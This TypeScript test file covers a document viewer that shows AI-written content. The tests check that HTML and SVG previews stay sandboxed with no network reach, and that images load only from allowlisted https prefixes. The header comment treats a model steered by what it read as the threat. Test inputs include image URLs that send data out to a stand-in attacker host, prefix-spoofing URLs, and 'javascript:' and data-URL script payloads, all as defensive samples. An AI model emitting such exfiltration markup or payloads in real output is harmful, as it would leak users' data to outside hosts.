/**
 * A previewed HTML page or SVG is written by a model, which may have been
 * steered by what it read: it renders in a sandbox, with no reach to the
 * network, and only a code document gets a preview at all.
 */

import { describe, expect, it, vi } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";

// The viewer's other views, which the preview does not use.
vi.mock("@/components/ui/ai-code-block", () => ({ CodeBlock: () => null }));
vi.mock("@/components/ui/ai-markdown", () => ({ Markdown: () => null }));

const {
  DocumentView,
  HtmlPreview,
  ImageView,
  PREVIEW_CSP,
  isLoadableImage,
  isPreviewableTitle,
} = await import("../base/ui/document-viewer/document-viewer");

describe("an image document", () => {
  const HOSTS = ["https://cdn.example.com/"];
  const draw = (content: string, imagePrefixes?: readonly string[]) =>
    renderToStaticMarkup(
      <ImageView
        content={content}
        title="chart"
        imagePrefixes={imagePrefixes}
      />
    );

  it("draws an image that is its own data, wherever the app is", () => {
    for (const content of [
      "data:image/png;base64,iVBORw0KGgo=",
      "data:image/svg+xml;utf8,<svg/>",
      "blob:https://app.example.com/5f0c",
    ]) {
      expect(draw(content), content).toContain("<img");
    }
  });

  it("fetches nothing for an address no host list names, and shows the address instead", () => {
    const html = draw("https://attacker.example/p.png?d=secret");
    expect(html).not.toContain("<img");
    expect(html).not.toContain("src=");
    expect(html).toContain("https://attacker.example/p.png?d=secret");
  });

  it("draws an address under a prefix the app named, and only under one", () => {
    expect(draw("https://cdn.example.com/a.png", HOSTS)).toContain(
      'src="https://cdn.example.com/a.png"'
    );
    for (const content of [
      "https://cdn.example.com.attacker.example/a.png",
      "https://attacker.example/https://cdn.example.com/a.png",
      "http://cdn.example.com/a.png",
      " https://cdn.example.com/a.png",
      "//cdn.example.com/a.png",
      "/relative.png",
      "javascript:alert(1)",
      "data:text/html,<script>alert(1)</script>",
    ]) {
      expect(isLoadableImage(content, HOSTS), content).toBe(false);
      expect(draw(content, HOSTS), content).not.toContain("<img");
    }
  });

  it("takes no prefix that is not an https address", () => {
    for (const prefix of ["", "https://", "http://cdn.example.com/", "/"]) {
      expect(
        isLoadableImage("https://cdn.example.com/a.png", [prefix]),
        prefix
      ).toBe(false);
    }
  });

  it("passes the host list through the kind switch", () => {
    const html = renderToStaticMarkup(
      <DocumentView
        kind="image"
        title="chart"
        content="https://cdn.example.com/a.png"
        imagePrefixes={HOSTS}
      />
    );
    expect(html).toContain("<img");
    expect(
      renderToStaticMarkup(
        <DocumentView
          kind="image"
          title="chart"
          content="https://cdn.example.com/a.png"
        />
      )
    ).not.toContain("<img");
  });
});

describe("HtmlPreview", () => {
  const html = renderToStaticMarkup(
    <HtmlPreview
      content={'<img src="https://attacker.example/p?d=secret">'}
      title="page.html"
    />
  );

  it("runs scripts only in an opaque origin", () => {
    expect(html).toContain('sandbox="allow-scripts"');
    expect(html).not.toContain("allow-same-origin");
  });

  it("puts the page under a policy that reaches no server", () => {
    expect(html).toContain("Content-Security-Policy");
    expect(PREVIEW_CSP).toContain("default-src 'none'");
    expect(PREVIEW_CSP).toMatch(/img-src data: blob:(;|$)/);
    expect(PREVIEW_CSP).not.toMatch(/https?:|\*/);
  });
});

describe("isPreviewableTitle", () => {
  it("names the extensions with a rendered form", () => {
    expect(isPreviewableTitle("page.html")).toBe(true);
    expect(isPreviewableTitle("logo.SVG")).toBe(true);
    expect(isPreviewableTitle("notes.md")).toBe(false);
  });
});
